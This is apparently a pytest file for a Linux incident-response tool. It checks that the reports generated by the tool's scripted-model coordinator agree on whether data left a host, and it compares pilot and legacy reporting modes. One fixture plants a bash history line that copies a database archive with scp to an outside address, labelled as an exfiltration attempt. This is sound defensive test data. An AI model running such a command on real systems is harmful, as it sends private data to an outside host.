"""Check report consistency across pilot modes."""

from __future__ import annotations

import dataclasses
import hashlib
from pathlib import Path

import pytest

from linuxir.agents.coordinator import Coordinator
from linuxir.config import CaseConfig
from linuxir.llm import FakeClient
from linuxir.pilot_replay import Read, Scenario, ScriptedModel, scenario_library, write_case
from linuxir.report import write_reports

SC = {s.name: s for s in scenario_library()}


def _digest(root: Path) -> str:
    h = hashlib.sha256()
    for p in sorted(root.rglob("*")):
        h.update(str(p.relative_to(root)).encode())
        if p.is_file() and not p.is_symlink():
            h.update(p.read_bytes())
    return h.hexdigest()


def _failed_command() -> Scenario:
    hist = "scp /srv/db.tar ops@203.0.113.9:/in\nlost connection\n"
    return Scenario(
        "failed_command",
        files={"home/u/.bash_history": hist},
        reads={
            "disk": [
                Read(
                    "read",
                    "home/u/.bash_history",
                    [("scp /srv/db.tar ops@203.0.113.9:/in", "Exfil attempt via scp upload")],
                )
            ]
        },
        labels={},
        negative=True,
    )


CASES = {
    "inbound_copy": SC["inbound_copy"],
    "failed_command": _failed_command(),
    "contradictory_approvals": SC["contradictory_approvals"],
}


def _run(sc: Scenario, base: Path, variant: str):
    case = CaseConfig.from_yaml(write_case(sc, base, variant))
    before = _digest(case.evidence_scope[0])
    model = ScriptedModel(sc, case.evidence_scope[0])
    result = Coordinator(case, FakeClient(model.responder), max_iterations=1).run()
    write_reports(result)
    vault = case.vault_path
    docs = {
        p.name: p.read_text()
        for p in vault.rglob("*.md")
        if p.name in ("compromise-answers.md", "recommendations.md", "attacker-profile.md")
    }
    docs["analysis-polished.md"] = (vault / "analysis-polished.md").read_text()
    assert _digest(case.evidence_scope[0]) == before
    return result, docs


@pytest.mark.parametrize("name", sorted(CASES))
def test_reports_agree_on_transfer_outcome(tmp_path, name):
    sc = CASES[name]
    result, docs = _run(sc, tmp_path / "pilot", "conditional")
    q10 = docs["compromise-answers.md"].split("### 10.")[1].split("### 11.")[0]
    profile = docs["attacker-profile.md"]
    recs = docs["recommendations.md"]
    polished = docs["analysis-polished.md"]
    assert "**Yes" not in q10
    assert "Data theft / exfiltration" not in profile
    assert "Scope the exfiltrated data" not in recs
    assert "## Transfer assessment (audited)" in polished
    for a in result.transfer_assessments:
        assert a.summary in polished and a.transfer_id in q10
    if name == "contradictory_approvals":
        assert "Flagged for analyst review" in q10 and "records conflict" in recs
    if name == "failed_command":
        assert "No transfer of data off the host was observed" in q10
    if name == "inbound_copy":
        assert "direction inbound" in result.transfer_assessments[0].summary


def test_confirmed_case_is_consistent_everywhere(tmp_path):
    result, docs = _run(SC["unauthorized_delivery"], tmp_path, "conditional")
    q10 = docs["compromise-answers.md"].split("### 10.")[1].split("### 11.")[0]
    assert "**Yes — unauthorized disclosure is confirmed for transfer T1" in q10
    assert "Data theft / exfiltration" in docs["attacker-profile.md"]
    assert "Scope the exfiltrated data" in docs["recommendations.md"]
    assert "confirmed exfiltration" in docs["analysis-polished.md"]


def test_disable_pilot_and_regenerate_in_fresh_workspace(tmp_path):
    sc = dataclasses.replace(_failed_command())
    pilot, pilot_docs = _run(sc, tmp_path / "pilot", "conditional")
    legacy, legacy_docs = _run(sc, tmp_path / "legacy", "legacy")
    assert legacy.transfer is None and pilot.transfer is not None
    legacy_q10 = legacy_docs["compromise-answers.md"].split("### 10.")[1].split("### 11.")[0]
    pilot_q10 = pilot_docs["compromise-answers.md"].split("### 10.")[1].split("### 11.")[0]
    # Rollback restores the legacy keyword answer; the disputed pilot report is retained.
    assert "data exfiltration is indicated" in legacy_q10
    assert "No transfer of data off the host was observed" in pilot_q10
    assert (tmp_path / "pilot" / "ws" / "vault").exists()
    assert not (tmp_path / "legacy" / "ws" / "runs").exists()
